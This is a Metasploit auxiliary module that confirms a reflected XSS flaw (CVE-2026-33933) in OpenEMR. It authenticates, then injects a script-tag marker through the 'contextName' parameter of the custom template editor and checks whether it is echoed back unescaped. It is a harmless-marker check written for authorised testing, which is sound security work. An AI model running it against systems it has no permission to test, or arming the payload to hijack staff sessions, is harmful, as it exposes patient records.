class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'           => 'OpenEMR prior to 8.0.0.3 Custom Template Editor Reflected XSS',
        'Description'    => %q{
          Reflected cross-site scripting (CWE-79) in library/custom_template/custom_template.php
          in OpenEMR from 7.0.2.1 prior to 8.0.0.3. The 'contextName' GET parameter is echoed
          unescaped into an <h3> element when no matching customlists row exists, allowing
          arbitrary JavaScript execution in an authenticated staff member's session via a
          crafted URL. Patched by wrapping the output in text(). This module confirms
          reflection of an unescaped marker only.
        },
        'Author'         => [
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License'        => MSF_LICENSE,
        'References'     => [
          ['CVE', '2026-33933']
        ],
        'DisclosureDate' => 'Mar 24, 2026',
        'Notes'          => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default']),
        OptString.new('XSS_MARKER', [false, 'XSS marker payload to inject', 'amender99<script>amenderXSS</script>'])
      ]
    )
  end

  def authenticate
    print_status('Attempting authentication...')

    auth_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method'    => 'POST',
      'uri'       => auth_uri,
      'vars_get'  => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider'                 => 'Default',
        'authUser'                     => datastore['USERNAME'],
        'clearPass'                    => datastore['PASSWORD'],
        'languageChoice'               => '1'
      }
    )

    unless res
      print_error('No response received during authentication')
      return nil
    end

    if ![200, 301, 302, 303].include?(res.code)
      print_error("Authentication failed with HTTP status #{res.code}")
      return nil
    end

    if res.body.include?('login_screen.php') || res.body.include?('error=1') || res.body.include?('Access denied')
      print_error('Authentication failed - invalid credentials or access denied')
      return nil
    end

    cookies = res.get_cookies
    if cookies.nil? || cookies.empty?
      print_error('No session cookie received')
      return nil
    end

    print_good('Authentication successful')
    cookies
  end

  def check_xss(cookie)
    marker = datastore['XSS_MARKER']
    vuln_uri = normalize_uri(target_uri.path, 'library', 'custom_template', 'custom_template.php')

    print_status("Injecting XSS marker via contextName parameter at #{vuln_uri}")

    res = send_request_cgi(
      'method'   => 'GET',
      'uri'      => vuln_uri,
      'cookie'   => cookie,
      'vars_get' => {
        'contextName' => marker,
        'action'      => 'listcategory',
        'category'    => marker
      }
    )

    unless res
      print_error('No response received from vulnerable endpoint')
      return false
    end

    print_status("Response status: #{res.code}, Length: #{res.body.length} bytes")

    body = res.body

    if body.include?('<script>amenderXSS</script>')
      idx = body.index('<script>amenderXSS</script>')
      context_start = [0, idx - 120].max
      context_end = [body.length, idx + 120].min
      context = body[context_start...context_end]

      print_line('=' * 60)
      print_line(context)
      print_line('=' * 60)

      print_good('CONFIRMED: marker reflected unescaped (raw <script> present)')
      print_good('[+] File content:')
      print_line(context)

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: 'Reflected XSS in contextName parameter confirmed'
      )

      return true
    end

    if body.include?('amender99') && body.include?('<script>')
      print_status('Marker prefix found with script tags in page')
      print_good('CONFIRMED: XSS reflection detected')
      print_good('[+] File content:')
      idx = body.index('amender99')
      context_start = [0, idx - 60].max
      context_end = [body.length, idx + 150].min
      print_line(body[context_start...context_end])

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: 'Reflected XSS in contextName parameter confirmed'
      )

      return true
    end

    if body.include?('&lt;script&gt;amenderXSS')
      print_error('NOT CONFIRMED: marker present but HTML-escaped (patched)')
      return false
    end

    print_error('NOT CONFIRMED: marker not reflected')
    false
  end

  def run
    print_status("Target: #{rhost}:#{rport}")
    print_status("Username: #{datastore['USERNAME']}")

    cookie = authenticate
    unless cookie
      print_error('Authentication failed, cannot proceed')
      return
    end

    if check_xss(cookie)
      print_good('CVE-2026-33933 reflected XSS confirmed!')
    else
      print_error('Vulnerability not confirmed')
    end
  end
end